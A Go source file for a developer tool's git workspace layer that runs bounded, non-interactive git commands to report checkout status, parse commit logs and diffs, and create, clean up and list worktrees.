package workspace

import (
	"bufio"
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"log/slog"
	"os"
	"os/exec"
	"path/filepath"

	"github.com/ByteTrue/byspace/internal/proc"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
	"unicode/utf8"
)

// git prints %(upstream:track) as "ahead 3, behind 2", either half omitted when it is zero.
var (
	aheadTrackPattern  = regexp.MustCompile(`ahead (\d+)`)
	behindTrackPattern = regexp.MustCompile(`behind (\d+)`)
)

type CheckoutStatus struct {
	Cwd           string  `json:"cwd"`
	IsGit         bool    `json:"isGit"`
	RepoRoot      *string `json:"repoRoot"`
	MainRepoRoot  *string `json:"mainRepoRoot,omitempty"`
	CurrentBranch *string `json:"currentBranch"`
	DefaultBranch *string `json:"defaultBranch"`
	IsDirty       *bool   `json:"isDirty"`
	BaseRef       *string `json:"baseRef"`
	// UpstreamRef is the full ref currentBranch tracks, as git reports it for `<branch>@{upstream}`:
	// "refs/remotes/origin/main", "refs/remotes/upstream/main" on a fork, or a "refs/heads/..." ref
	// for a branch tracking a local branch. Null when there is no upstream.
	//
	// The new-workspace picker uses it verbatim to decide where a fresh worktree starts. Composing
	// the ref from "origin/" + branch is wrong twice over: the remote is not always origin, and the
	// upstream branch can be named differently. Without it the picker fell back to the local ref and
	// carried unpushed commits into every new worktree.
	UpstreamRef            *string `json:"upstreamRef"`
	AheadBehind            any     `json:"aheadBehind"`
	AheadOfOrigin          *int    `json:"aheadOfOrigin"`
	BehindOfOrigin         *int    `json:"behindOfOrigin"`
	HasRemote              bool    `json:"hasRemote"`
	RemoteURL              *string `json:"remoteUrl"`
	IsBySpaceOwnedWorktree bool    `json:"isBySpaceOwnedWorktree"`
	Error                  any     `json:"error"`
	// No omitempty: the protocol requires requestId as a string, and an omitted key is undefined.
	// A broadcast has no request to name, so it carries the empty string — which the schema accepts.
	RequestID string `json:"requestId"`
}

type CommitFile struct {
	Path      string `json:"path"`
	Status    string `json:"status"` // "added" | "modified" | "deleted" | "renamed"
	Additions int    `json:"additions"`
	Deletions int    `json:"deletions"`
}

type Commit struct {
	Sha        string       `json:"sha"`
	ShortSha   string       `json:"shortSha"`
	Subject    string       `json:"subject"`
	AuthorName string       `json:"authorName"`
	AuthorDate string       `json:"authorDate"`
	IsOnRemote bool         `json:"isOnRemote"`
	IsOnBase   bool         `json:"isOnBase"`
	Files      []CommitFile `json:"files"`
}

// MaxDiffLineChars bounds the content of one diff line.
//
// A minified bundle or a one-line JSON file is a single line of hundreds of thousands of
// characters. Highlighting it blocks the renderer, and the user cannot read one line that long
// anyway — the client shows the truncated line with a marker rather than freezing.
//
// Ported from MAX_DIFF_HIGHLIGHT_LINE_CHARS in diff-highlighter.ts.
const MaxDiffLineChars = 10000

type DiffLine struct {
	Type    string `json:"type"` // "add" | "remove" | "context" | "header"
	Content string `json:"content"`
}

type DiffHunk struct {
	OldStart int        `json:"oldStart"`
	OldCount int        `json:"oldCount"`
	NewStart int        `json:"newStart"`
	NewCount int        `json:"newCount"`
	Lines    []DiffLine `json:"lines"`
}

type ParsedDiffFile struct {
	Path string `json:"path"`
	// OldPath is set only for renames and copies, and is what the client needs to revert one:
	// `git checkout -- <new>` alone leaves the old path deleted.
	OldPath   string     `json:"oldPath,omitempty"`
	IsNew     bool       `json:"isNew"`
	IsDeleted bool       `json:"isDeleted"`
	Additions int        `json:"additions"`
	Deletions int        `json:"deletions"`
	Hunks     []DiffHunk `json:"hunks"`
	Status    string     `json:"status,omitempty"`
}

type WorktreeEntry struct {
	WorktreePath string `json:"worktreePath"`
	Branch       string `json:"branch"`
	HeadSha      string `json:"headSha"`
}

// gitLocalTimeout bounds commands that only read local state.
//
// Matches the node daemon's 30s default: large repositories on Windows can spend seconds in a
// single read, and a tighter bound turns a slow read into an unexplained deadline.
const gitLocalTimeout = 30 * time.Second

// gitMutationTimeout bounds commands that change the working tree or repository. `git worktree
// add` copies every file of a fresh checkout — 13s for one real repository on Windows — so the
// local-read budget killed it halfway, left a locked partial worktree behind, and surfaced only
// git's progress output as the error.
const gitMutationTimeout = 120 * time.Second

// gitPruneTimeout bounds `git worktree prune`, which walks every worktree admin directory.
const gitPruneTimeout = 30 * time.Second

// gitNetworkTimeout bounds commands that talk to a remote.
//
// A single timeout for everything made `git pull`/`fetch` fail after 5s on any real network —
// and reported it as an opaque context deadline. The node daemon allows 120s for a fetch.
const gitNetworkTimeout = 120 * time.Second

// GitNetworkTimeout exposes the remote-command budget to callers outside this package (the
// daemon's background fetch), so they bound a stalled remote with the same number everything else
// uses instead of inventing a second one.
const GitNetworkTimeout = gitNetworkTimeout

// gitNetworkCommands need the longer budget and must never block on a credential prompt.
var gitNetworkCommands = map[string]bool{
	"pull":      true,
	"fetch":     true,
	"push":      true,
	"clone":     true,
	"ls-remote": true,
}

// gitMutationCommands rewrite the index or working tree and can take as long as a checkout on a
// large repository.
var gitMutationCommands = map[string]bool{
	"add":         true,
	"am":          true,
	"apply":       true,
	"branch":      true,
	"checkout":    true,
	"cherry-pick": true,
	"clean":       true,
	"commit":      true,
	"merge":       true,
	"mv":          true,
	"rebase":      true,
	"reset":       true,
	"restore":     true,
	"revert":      true,
	"rm":          true,
	"stash":       true,
	"switch":      true,
}

func gitCommandTimeout(args []string) time.Duration {
	for len(args) >= 2 {
		if args[0] != "-c" {
			break
		}
		args = args[2:]
	}
	if len(args) == 0 {
		return gitLocalTimeout
	}
	command := args[0]
	if gitNetworkCommands[command] {
		return gitNetworkTimeout
	}
	if command == "worktree" {
		if len(args) > 1 && args[1] == "prune" {
			return gitPruneTimeout
		}
		if len(args) > 1 && args[1] == "list" {
			return gitLocalTimeout
		}
		return gitMutationTimeout
	}
	if gitMutationCommands[command] {
		return gitMutationTimeout
	}
	return gitLocalTimeout
}

// gitEnv is the environment every git child gets.
//
// GIT_TERMINAL_PROMPT=0: a fetch against a repository that needs credentials would otherwise sit
// waiting for a prompt nobody can answer until the timeout fires.
//
// GIT_EDITOR / GIT_SEQUENCE_EDITOR / GIT_MERGE_AUTOEDIT: a merge, pull, rebase or commit that wants
// a message runs `core.editor` — on a developer's machine an interactive GUI such as
// `code --wait` — so the git call blocks while a window appears on their screen and the operation
// looks hung. The daemon and its terminals have nobody to type into that editor. Git also skips the
// editor when stdin is not a TTY, which is why this only bites in a pty (an agent's terminal); set
// it here so no call site has to know that.
func gitEnv(base []string) []string {
	return append(base,
		"GIT_OPTIONAL_LOCKS=0",
		"LC_ALL=C",
		"GIT_TERMINAL_PROMPT=0",
		// Never let git fall back to an interactive pager in a daemon context.
		"GIT_PAGER=cat",
		"GIT_EDITOR=true",
		"GIT_SEQUENCE_EDITOR=true",
		"GIT_MERGE_AUTOEDIT=no",
	)
}

// Git runs one git command in cwd and returns its trimmed stdout.
//
// Exported for internal/gitdiff, which must run git through this scheduler: a second entry point
// would undo the bound this package keeps on the daemon's own git process count.
// CanonicalCwd is the spelling every comparison of two working directories must use. Windows
// hands the same checkout back with either slash depending on whether the path came from the
// client or from the watcher, so a raw string comparison silently keeps them apart.
func CanonicalCwd(cwd string) string {
	return filepath.ToSlash(filepath.Clean(cwd))
}

func Git(ctx context.Context, cwd string, args ...string) (string, error) {
	return runGit(ctx, cwd, args...)
}

func GitRawOutput(ctx context.Context, cwd string, args ...string) (string, error) {
	return runGitInputMode(ctx, cwd, "", false, args...)
}

// GitWithInput is Git with input on stdin, for the commands that batch paths
// (`hash-object --stdin-paths`).
func GitWithInput(ctx context.Context, cwd, input string, args ...string) (string, error) {
	return runGitInput(ctx, cwd, input, args...)
}

func runGit(ctx context.Context, cwd string, args ...string) (string, error) {
	return runGitInput(ctx, cwd, "", args...)
}

type gitCommandError struct {
	err     error
	stderr  string
	stdout  string
	message string
}

func (e *gitCommandError) Error() string {
	if e.message != "" {
		return e.message
	}
	if e.stderr != "" {
		return e.stderr
	}
	return e.err.Error()
}

func (e *gitCommandError) Unwrap() error {
	return e.err
}

func runGitInput(ctx context.Context, cwd, input string, args ...string) (string, error) {
	return runGitInputMode(ctx, cwd, input, true, args...)
}

func runGitInputMode(ctx context.Context, cwd, input string, trimSpace bool, args ...string) (string, error) {
	return runGitAttempt(ctx, cwd, input, trimSpace, nil, args...)
}

func runGitAttempt(ctx context.Context, cwd, input string, trimSpace bool, pull *pullAttempt, args ...string) (string, error) {
	timeout := gitCommandTimeout(args)
	cctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	// Bounded: the daemon polls every subscribed workspace each second, and an unbounded burst
	// of git processes makes the machine stutter and queues the user's own git commands behind
	// ours.
	release, acquireErr := acquireGitSlot(cctx)
	if acquireErr != nil {
		return "", acquireErr
	}
	defer release()
	return runGitInSlot(cctx, cwd, input, trimSpace, pull, args...)
}

func runGitInSlot(cctx context.Context, cwd, input string, trimSpace bool, pull *pullAttempt, args ...string) (string, error) {
	index, _ := cctx.Value(comparisonIndexKey{}).(string)
	if index != "" {
		args = append([]string{"-c", "core.splitIndex=false", "-c", "core.fsmonitor=false", "-c", "core.untrackedCache=false"}, args...)
	}
	cmd := proc.CommandContext(cctx, "git", args...)
	cmd.Dir = cwd
	// GIT_TERMINAL_PROMPT=0: a fetch against a repository that needs credentials would
	// otherwise sit waiting for a prompt nobody can answer, until the timeout fires.
	cmd.Env = gitEnv(cmd.Environ())
	if index != "" {
		cmd.Env = append(cmd.Env, "GIT_INDEX_FILE="+index)
	}
	if pull != nil {
		cmd.Env = append(cmd.Env, "GIT_TRACE2_EVENT="+pull.trace)
	}
	if input != "" {
		cmd.Stdin = strings.NewReader(input)
	}
	var out bytes.Buffer
	var stderr bytes.Buffer
	cmd.Stdout = &out
	cmd.Stderr = &stderr
	startedAt := time.Now()
	err := cmd.Run()
	if err != nil {
		stderrMsg := strings.TrimSpace(stderr.String())
		if pull != nil {
			pull.conflict = bytes.Contains(out.Bytes(), []byte("CONFLICT ("))
			if stderrMsg == "" {
				stderrMsg = strings.TrimSpace(out.String())
			}
		}
		if cctx.Err() != nil {
			reason := "timed out"
			if errors.Is(cctx.Err(), context.Canceled) {
				reason = "was canceled"
			}
			message := fmt.Sprintf("git %s %s after %s", strings.Join(args, " "), reason, time.Since(startedAt).Round(time.Millisecond))
			err = &gitCommandError{err: cctx.Err(), stderr: stderrMsg, message: message}
		} else if stderrMsg != "" || out.Len() != 0 {
			err = &gitCommandError{err: err, stderr: stderrMsg, stdout: out.String()}
		}
	}
	traceGitCommand(cwd, args, startedAt, time.Since(startedAt), out.String(), err)
	if err != nil {
		return "", err
	}
	if trimSpace {
		return strings.TrimSpace(out.String()), nil
	}
	return out.String(), nil
}

// traceGitCommand appends one JSON line per git invocation when BYSPACE_GIT_TRACE_FILE is set.
//
// The daemon runs git on a timer, several at a time, and a workspace that feels slow gives no clue
// which of them is responsible. This is the same escape hatch the node daemon has, so a support
// session that already knows how to read the trace keeps working.
//
// Failures here are swallowed on purpose: tracing must never change what the command returns.
func traceGitCommand(cwd string, args []string, startedAt time.Time, elapsed time.Duration, stdout string, err error) {
	path := strings.TrimSpace(os.Getenv("BYSPACE_GIT_TRACE_FILE"))
	if path == "" {
		return
	}
	entry := map[string]any{
		"cwd":         cwd,
		"args":        args,
		"startedAtMs": startedAt.UnixMilli(),
		"durationMs":  elapsed.Milliseconds(),
		"ok":          err == nil,
		"stdoutBytes": len(stdout),
	}
	if err != nil {
		entry["error"] = err.Error()
	}
	line, marshalErr := json.Marshal(entry)
	if marshalErr != nil {
		return
	}
	traceMu.Lock()
	defer traceMu.Unlock()
	f, openErr := os.OpenFile(path, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o600)
	if openErr != nil {
		return
	}
	defer f.Close()
	_, _ = f.Write(append(line, '\n'))
}

var traceMu sync.Mutex

// GetCheckoutStatus inspects the git repository at cwd and builds a CheckoutStatus payload.
func GetCheckoutStatus(ctx context.Context, cwd, requestID string) CheckoutStatus {
	absCwd, err := filepath.Abs(cwd)
	if err != nil {
		absCwd = cwd
	}
	if strings.HasSuffix(filepath.Clean(absCwd), string(filepath.Separator)+"chief") {
		return CheckoutStatus{
			Cwd:       cwd,
			IsGit:     false,
			HasRemote: false,
			RequestID: requestID,
		}
	}
	// Resolve the metadata directory with the existing status probe. This
	// path runs on every refresh, even in repos without worktree metadata.
	location, err := runGit(ctx, absCwd, "rev-parse", "--show-toplevel", "--absolute-git-dir")
	topLevel, gitDir, _ := strings.Cut(location, "\n")
	topLevel = strings.TrimSuffix(topLevel, "\r")
	if err != nil || topLevel == "" {
		return CheckoutStatus{
			Cwd:       cwd,
			IsGit:     false,
			HasRemote: false,
			RequestID: requestID,
		}
	}

	head, _ := GitRawOutput(ctx, absCwd, "symbolic-ref", "--quiet", "HEAD")
	head = trimPullLineEnding(head)
	branch := strings.TrimPrefix(head, "refs/heads/")
	var branchPtr *string
	if branch != "" {
		branchPtr = &branch
	}

	porcelain, _ := runGit(ctx, absCwd, "--no-optional-locks", "status", "--porcelain")
	dirty := porcelain != ""

	// The selected base identifies the comparison even while the tree is dirty.
	var baseRefPtr *string
	var aheadBehind any
	if base := checkoutDiffBase(ctx, absCwd, gitDir); base != "" {
		baseRefPtr = &base
		if !dirty && branch != "" && base != branch {
			if out, behindErr := runGit(ctx, absCwd, "rev-list", "--left-right", "--count", base+"..."+head); behindErr == nil {
				if fields := strings.Fields(out); len(fields) == 2 {
					behind, behindErr := strconv.Atoi(fields[0])
					ahead, aheadErr := strconv.Atoi(fields[1])
					if behindErr == nil && aheadErr == nil {
						aheadBehind = map[string]int{"ahead": ahead, "behind": behind}
					}
				}
			}
		}
	}

	remoteURL := OriginRemoteURL(ctx, absCwd)
	hasRemote := remoteURL != ""
	var remotePtr *string
	if hasRemote {
		remotePtr = &remoteURL
	}

	// The upstream is read from git rather than composed: on a fork the remote is "upstream", and
	// the tracking branch is not always named after the local one.
	var upstreamRefPtr *string
	var aheadOfOriginPtr, behindOfOriginPtr *int
	if branch != "" {
		if ref, ahead, behind, ok := upstreamStatus(ctx, absCwd, branch); ok {
			upstreamRefPtr = &ref
			aheadOfOriginPtr = &ahead
			behindOfOriginPtr = &behind
		}
	}

	var defaultBranchPtr *string
	if def := DetectDefaultBranch(ctx, topLevel); def != "" {
		defaultBranchPtr = &def
	}

	return CheckoutStatus{
		Cwd:                    cwd,
		IsGit:                  true,
		RepoRoot:               &topLevel,
		CurrentBranch:          branchPtr,
		DefaultBranch:          defaultBranchPtr,
		IsDirty:                &dirty,
		BaseRef:                baseRefPtr,
		UpstreamRef:            upstreamRefPtr,
		AheadBehind:            aheadBehind,
		AheadOfOrigin:          aheadOfOriginPtr,
		BehindOfOrigin:         behindOfOriginPtr,
		HasRemote:              hasRemote,
		RemoteURL:              remotePtr,
		IsBySpaceOwnedWorktree: false,
		RequestID:              requestID,
	}
}

// upstreamStatus reports the branch's upstream ref and how far the branch has diverged from it.
//
// The divergence is what the archive confirmation reads: "1 unpushed commit" is the difference
// between deleting a worktree and deleting work. git already tracks both halves — the tracking ref
// via %(upstream) and the counts via %(upstream:track) — so they are read together in one call
// instead of a second rev-list.
//
// A branch with no configured upstream falls back to origin/<branch> when that ref exists, because
// a freshly created worktree usually has one and no tracking config. A branch whose upstream is gone
// reports nothing: 0/0 would read as "in sync" for a branch that cannot be pushed at all.
func upstreamStatus(ctx context.Context, cwd, branch string) (string, int, int, bool) {
	out, err := runGit(ctx, cwd, "for-each-ref", "--format=%(upstream)%00%(upstream:track,nobracket)",
		"refs/heads/"+branch)
	if err != nil {
		return "", 0, 0, false
	}
	ref, track, _ := strings.Cut(strings.TrimSpace(out), "\x00")
	ref = strings.TrimSpace(ref)
	if ref == "" {
		return sameNameOriginStatus(ctx, cwd, branch)
	}
	if track == "gone" {
		return "", 0, 0, false
	}
	return ref, trackAhead(track), trackBehind(track), true
}

// sameNameOriginStatus measures a branch against origin/<branch> when git has no upstream configured
// for it.
func sameNameOriginStatus(ctx context.Context, cwd, branch string) (string, int, int, bool) {
	ref := "refs/remotes/origin/" + branch
	if _, err := runGit(ctx, cwd, "show-ref", "--verify", "--quiet", ref); err != nil {
		return "", 0, 0, false
	}
	out, err := runGit(ctx, cwd, "rev-list", "--left-right", "--count", ref+"...refs/heads/"+branch)
	if err != nil {
		return "", 0, 0, false
	}
	fields := strings.Fields(out)
	if len(fields) != 2 {
		return "", 0, 0, false
	}
	// Left is the remote side (behind), right is the local side (ahead).
	behind, behindErr := strconv.Atoi(fields[0])
	ahead, aheadErr := strconv.Atoi(fields[1])
	if behindErr != nil || aheadErr != nil {
		return "", 0, 0, false
	}
	return ref, ahead, behind, true
}

// trackAhead reads "ahead 3" out of git's %(upstream:track) text.
func trackAhead(track string) int {
	if m := aheadTrackPattern.FindStringSubmatch(track); len(m) == 2 {
		if value, err := strconv.Atoi(m[1]); err == nil {
			return value
		}
	}
	return 0
}

// trackBehind reads "behind 3" out of git's %(upstream:track) text.
func trackBehind(track string) int {
	if m := behindTrackPattern.FindStringSubmatch(track); len(m) == 2 {
		if value, err := strconv.Atoi(m[1]); err == nil {
			return value
		}
	}
	return 0
}

// commitLogFormat is the record format ListCommits asks git for.
//
// The record separator and the field separator have to be characters git will never print in a
// subject, or a commit message containing a tab would shift every later field.
const (
	commitLogFormat     = "%x1e%H%x00%h%x00%an%x00%aI%x00%s"
	commitBaseLogLimit  = 10
	commitFieldSep      = "\x00"
	commitRecordSep     = "\x1e"
	commitRawStatusMark = ":"
)

// ListCommits lists the commits the panel shows: the branch's own work first, then the base's recent history.
//
// Ported from listCheckoutCommits. Three things matter and none is "just run git log":
//
//   - When the branch being viewed IS the comparison base, there is nothing ahead of it. Node still lists the base's
//     recent commits, marked `isOnBase`, so the panel shows history instead of an empty box. `baseRef` is null in that
//     case — the client renders "no commits ahead" from it, and naming a base that is the current branch would be wrong.
//   - Otherwise the branch's commits come from `<merge-base>..HEAD`, so commits the base gained after this branch
//     started are not counted as work done here.
//   - Every commit carries its file list. The panel fetches one file diff per entry, so a commit with no files renders
//     an empty diff view — which looks like a broken panel rather than a commit that touched nothing.
func ListCommits(ctx context.Context, cwd string, limit int) (*string, []Commit, error) {
	if limit <= 0 {
		limit = 30
	}
	currentBranch, err := runGit(ctx, cwd, "rev-parse", "--abbrev-ref", "HEAD")
	branch := strings.TrimSpace(currentBranch)
	if err != nil || branch == "" || branch == "HEAD" {
		// Detached HEAD or not a repository: there is no branch to compare, and saying so is the honest answer.
		return nil, []Commit{}, nil
	}

	base := ResolveDiffBaseRef(ctx, cwd)
	baseName := strings.TrimPrefix(base, "origin/")
	unpushed := unpushedCommitShas(ctx, cwd)

	ahead := make([]Commit, 0, 32)
	var comparisonBase *string
	if base != "" && baseName != branch {
		if ancestor, mergeErr := runGit(ctx, cwd, "merge-base", base, "HEAD"); mergeErr == nil {
			if trimmed := strings.TrimSpace(ancestor); trimmed != "" {
				out, logErr := runGit(ctx, cwd, "log", "-n", strconv.Itoa(limit),
					"--root", "--diff-merges=first-parent", "--format="+commitLogFormat, "--raw", "--numstat", "-M",
					trimmed+"..HEAD")
				if logErr != nil {
					return nil, []Commit{}, logErr
				}
				ahead = parseCommits(out, unpushed, false)
				resolved := base
				comparisonBase = &resolved
			}
		}
	}

	// The base's recent history, marked `isOnBase`. Without it a branch with no commits of its own shows nothing at
	// all, which reads as a failure rather than as "this branch has nothing on top of its base".
	baseRevision := "HEAD"
	if comparisonBase != nil {
		if ancestor, mergeErr := runGit(ctx, cwd, "merge-base", *comparisonBase, "HEAD"); mergeErr == nil {
			if trimmed := strings.TrimSpace(ancestor); trimmed != "" {
				baseRevision = trimmed
			}
		}
	}
	baseOut, baseErr := runGit(ctx, cwd, "log", "-n", strconv.Itoa(commitBaseLogLimit),
		"--root", "--diff-merges=first-parent", "--format="+commitLogFormat, "--raw", "--numstat", "-M", baseRevision)
	if baseErr != nil {
		return comparisonBase, ahead, nil
	}
	commits := append(ahead, parseCommits(baseOut, unpushed, true)...)
	return comparisonBase, commits, nil
}

// parseCommits reads the `git log --raw --numstat -M` stream used by ListCommits.
//
// isOnBase says whether the commits came from the base's history: the panel groups them separately, and a commit that is
// both here and on the base would otherwise be presented as this branch's work.
func parseCommits(out string, unpushed map[string]bool, isOnBase bool) []Commit {
	commits := make([]Commit, 0, 32)
	for _, record := range strings.Split(out, commitRecordSep) {
		if strings.TrimSpace(record) == "" {
			continue
		}
		lines := strings.Split(record, "\n")
		fields := strings.Split(lines[0], commitFieldSep)
		if len(fields) < 5 {
			continue
		}
		sha := strings.TrimSpace(fields[0])
		if sha == "" {
			continue
		}
		commits = append(commits, Commit{
			Sha:        sha,
			ShortSha:   strings.TrimSpace(fields[1]),
			AuthorName: fields[2],
			AuthorDate: strings.TrimSpace(fields[3]),
			Subject:    fields[4],
			IsOnRemote: !unpushed[sha],
			IsOnBase:   isOnBase,
			Files:      parseCommitFiles(lines[1:]),
		})
	}
	return commits
}

// parseCommitFiles merges the `--raw` status lines and `--numstat` counts of one commit.
//
// git prints both blocks for the same paths, so the statuses are keyed first and the counts are
// attached per path; a file that only appears in one block still has to survive.
func parseCommitFiles(lines []string) []CommitFile {
	statuses := make(map[string]string)
	order := make([]string, 0, len(lines))
	files := make(map[string]*CommitFile)
	upsert := func(path string) *CommitFile {
		if existing, ok := files[path]; ok {
			return existing
		}
		entry := &CommitFile{Path: path}
		files[path] = entry
		order = append(order, path)
		return entry
	}
	for _, line := range lines {
		if line == "" {
			continue
		}
		if strings.HasPrefix(line, commitRawStatusMark) {
			if path, status := parseRawStatusLine(line); path != "" {
				statuses[path] = status
				upsert(path)
			}
			continue
		}
		parts := strings.Split(line, "\t")
		if len(parts) < 3 {
			continue
		}
		path := normalizeNumstatPath(strings.Join(parts[2:], "\t"))
		if path == "" {
			continue
		}
		entry := upsert(path)
		// "-" marks a binary file: git cannot count lines in it, and 0/0 is the same thing the
		// client renders for a binary placeholder.
		if parts[0] == "-" || parts[1] == "-" {
			continue
		}
		if additions, err := strconv.Atoi(parts[0]); err == nil {
			entry.Additions = additions
		}
		if deletions, err := strconv.Atoi(parts[1]); err == nil {
			entry.Deletions = deletions
		}
	}
	result := make([]CommitFile, 0, len(order))
	for _, path := range order {
		entry := files[path]
		entry.Status = statuses[path]
		result = append(result, *entry)
	}
	return result
}

// parseRawStatusLine reads one `--raw` line: `:<mode> <mode> <sha> <sha> <STATUS>\t<path>`.
//
// A rename or copy adds a second tab-separated path, and it is the destination the client opens,
// so that is the one this reports.
func parseRawStatusLine(line string) (path, status string) {
	tabParts := strings.Split(line, "\t")
	meta := tabParts[0]
	statusToken := meta[strings.LastIndex(meta, " ")+1:]
	letter := statusToken[:1]
	switch letter {
	case "A", "C":
		status = "added"
	case "M", "T":
		status = "modified"
	case "D":
		status = "deleted"
	case "R":
		status = "renamed"
	default:
		return "", ""
	}
	if letter == "R" || letter == "C" {
		return tabParts[len(tabParts)-1], status
	}
	if len(tabParts) < 2 {
		return "", ""
	}
	return tabParts[1], status
}

// normalizeNumstatPath resolves the `--numstat` path field, which abbreviates renames as
// `dir/{old => new}.txt` or `old => new`.
//
// Without this the file list carries a path that does not exist, and the panel's per-file diff
// request comes back empty.
func normalizeNumstatPath(pathField string) string {
	if start := strings.Index(pathField, "{"); start >= 0 {
		if end := strings.Index(pathField[start:], "}"); end >= 0 {
			end += start
			inner := pathField[start+1 : end]
			if arrow := strings.Index(inner, " => "); arrow >= 0 {
				prefix := pathField[:start]
				renamed := inner[arrow+4:]
				suffix := pathField[end+1:]
				return prefix + renamed + suffix
			}
		}
	}
	if arrow := strings.Index(pathField, " => "); arrow >= 0 {
		return pathField[arrow+4:]
	}
	return pathField
}

// unpushedCommitShas is the set of commits on HEAD that no remote ref contains.
//
// Empty when there is no remote: nothing is known to be pushed, so every commit reports as local-only instead of
// claiming to be on a remote that does not exist.
func unpushedCommitShas(ctx context.Context, cwd string) map[string]bool {
	out, err := runGit(ctx, cwd, "rev-list", "HEAD", "--not", "--remotes")
	if err != nil || strings.TrimSpace(out) == "" {
		return map[string]bool{}
	}
	shas := make(map[string]bool, 32)
	for _, line := range strings.Split(out, "\n") {
		if trimmed := strings.TrimSpace(line); trimmed != "" {
			shas[trimmed] = true
		}
	}
	return shas
}

// CreateWorktree creates a new git worktree with branch `slug` under worktreesBaseDir.
func CreateWorktree(ctx context.Context, repoCwd, worktreesBaseDir, slug, baseRef string) (string, string, error) {
	return createWorktree(ctx, repoCwd, worktreesBaseDir, slug, "", baseRef)
}

// createWorktree creates a new git worktree at `slug` checked out on a new branch `branchName`
// (defaulting to the resolved directory slug when `branchName` is empty).
func createWorktree(ctx context.Context, repoCwd, worktreesBaseDir, slug, branchName, baseRef string) (string, string, error) {
	// Validate before a single git call: the slug becomes a path component and the branch/base become
	// positional arguments that git still parses for options.
	if err := AssertSafeWorktreeSlug(slug); err != nil {
		return "", "", err
	}
	targetBranch := branchName
	if targetBranch != "" {
		if err := ValidateBranchName(ctx, repoCwd, targetBranch); err != nil {
			return "", "", err
		}
	}
	if strings.TrimSpace(baseRef) != "" {
		if err := AssertSafeGitRef(baseRef, "base ref"); err != nil {
			return "", "", err
		}
	}
	topLevel, err := runGit(ctx, repoCwd, "rev-parse", "--show-toplevel")
	if err != nil || topLevel == "" {
		return "", "", err
	}
	cleanSlug := strings.TrimSpace(slug)
	if cleanSlug == "" {
		cleanSlug = "wt-" + strconv.FormatInt(time.Now().Unix(), 36)
	}
	if targetBranch == "" {
		targetBranch = cleanSlug
	}
	wtPath := filepath.Join(worktreesBaseDir, filepath.Base(topLevel), cleanSlug)
	args := []string{"worktree", "add", "--no-track", "-b", targetBranch, wtPath}
	if strings.TrimSpace(baseRef) != "" {
		args = append(args, baseRef)
	}
	branchExisted, branchCheckErr := LocalBranchExists(ctx, topLevel, targetBranch)
	worktreeExisted := !pathAbsent(wtPath)
	if _, err := runGit(ctx, topLevel, args...); err != nil {
		cleanupFailedWorktreeAdd(ctx, topLevel, wtPath, targetBranch, !worktreeExisted, branchCheckErr == nil && !branchExisted)
		return "", "", err
	}
	return wtPath, targetBranch, nil
}

// cleanupFailedWorktreeAdd removes what a killed or rejected `git worktree add` left behind.
//
// The cleanup context is detached from the failed call's cancellation: a timeout that killed git
// mid-checkout is exactly when the partial locked worktree needs removing. Removing the worktree
// first lets `branch -D` release the branch the failed add created.
func cleanupFailedWorktreeAdd(ctx context.Context, repoRoot, wtPath, branch string, removeWorktree, removeBranch bool) {
	if !removeWorktree && !removeBranch {
		return
	}
	cleanupCtx, cancel := context.WithTimeout(context.WithoutCancel(ctx), gitPruneTimeout)
	defer cancel()
	if removeWorktree {
		_ = DeleteOwnedWorktree(cleanupCtx, repoRoot, wtPath)
	}
	if removeBranch {
		_, _ = runGit(cleanupCtx, repoRoot, "branch", "-D", branch)
	}
}

// CheckoutWorktree describes one existing git worktree returned by checkout.worktrees.list.
type CheckoutWorktree struct {
	Path        string  `json:"path"`
	BranchName  *string `json:"branchName"`
	Head        *string `json:"head"`
	CreatedAt   string  `json:"createdAt"`
	ContainsCwd bool    `json:"containsCwd"`
}

// ListCheckoutWorktrees returns usable git worktrees for repoCwd (excluding bare and prunable
// entries and missing directories), matching Paseo's listGitWorktrees.
func ListCheckoutWorktrees(ctx context.Context, repoCwd string) ([]CheckoutWorktree, error) {
	out, err := runGit(ctx, repoCwd, "worktree", "list", "--porcelain")
	if err != nil {
		lowered := strings.ToLower(err.Error())
		if strings.Contains(lowered, "not a git repository") {
			return []CheckoutWorktree{}, nil
		}
		return []CheckoutWorktree{}, err
	}

	activeWorktreeRoot := ""
	if topOut, topErr := runGit(ctx, repoCwd, "rev-parse", "--show-toplevel"); topErr == nil {
		activeWorktreeRoot = normalizeWorktreePathForCompare(strings.TrimSpace(topOut))
	}

	type rawWorktree struct {
		path       string
		branchName *string
		head       *string
		bare       bool
		prunable   bool
	}
	var parsed []rawWorktree
	var cur rawWorktree
	flush := func() {
		if cur.path != "" && !cur.bare && !cur.prunable {
			parsed = append(parsed, cur)
		}
		cur = rawWorktree{}
	}
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			flush()
			continue
		}
		switch {
		case strings.HasPrefix(line, "worktree "):
			cur.path = strings.TrimPrefix(line, "worktree ")
		case strings.HasPrefix(line, "HEAD "):
			h := strings.TrimPrefix(line, "HEAD ")
			cur.head = &h
		case strings.HasPrefix(line, "branch "):
			rawRef := strings.TrimPrefix(line, "branch ")
			branch := strings.TrimPrefix(rawRef, "refs/heads/")
			cur.branchName = &branch
		case line == "detached":
			cur.branchName = nil
		case line == "bare":
			cur.bare = true
		case line == "prunable" || strings.HasPrefix(line, "prunable "):
			cur.prunable = true
		}
	}
	flush()

	result := make([]CheckoutWorktree, 0, len(parsed))
	for _, entry := range parsed {
		createdAt, ok := readWorktreeCreatedAtISO(entry.path)
		if !ok {
			continue
		}
		result = append(result, CheckoutWorktree{
			Path:        entry.path,
			BranchName:  entry.branchName,
			Head:        entry.head,
			CreatedAt:   createdAt,
			ContainsCwd: activeWorktreeRoot != "" && normalizeWorktreePathForCompare(entry.path) == activeWorktreeRoot,
		})
	}
	return result, nil
}

func normalizeWorktreePathForCompare(p string) string {
	cleaned := filepath.Clean(strings.TrimSpace(p))
	if real, err := filepath.EvalSymlinks(cleaned); err == nil {
		return filepath.Clean(real)
	}
	return cleaned
}

func readWorktreeCreatedAtISO(worktreePath string) (string, bool) {
	info, err := os.Stat(worktreePath)
	if err != nil {
		return "", false
	}
	t := info.ModTime()
	if gitInfo, gitErr := os.Stat(filepath.Join(worktreePath, ".git")); gitErr == nil {
		if gitInfo.ModTime().Before(t) {
			t = gitInfo.ModTime()
		}
	}
	return t.UTC().Format(time.RFC3339Nano), true
}

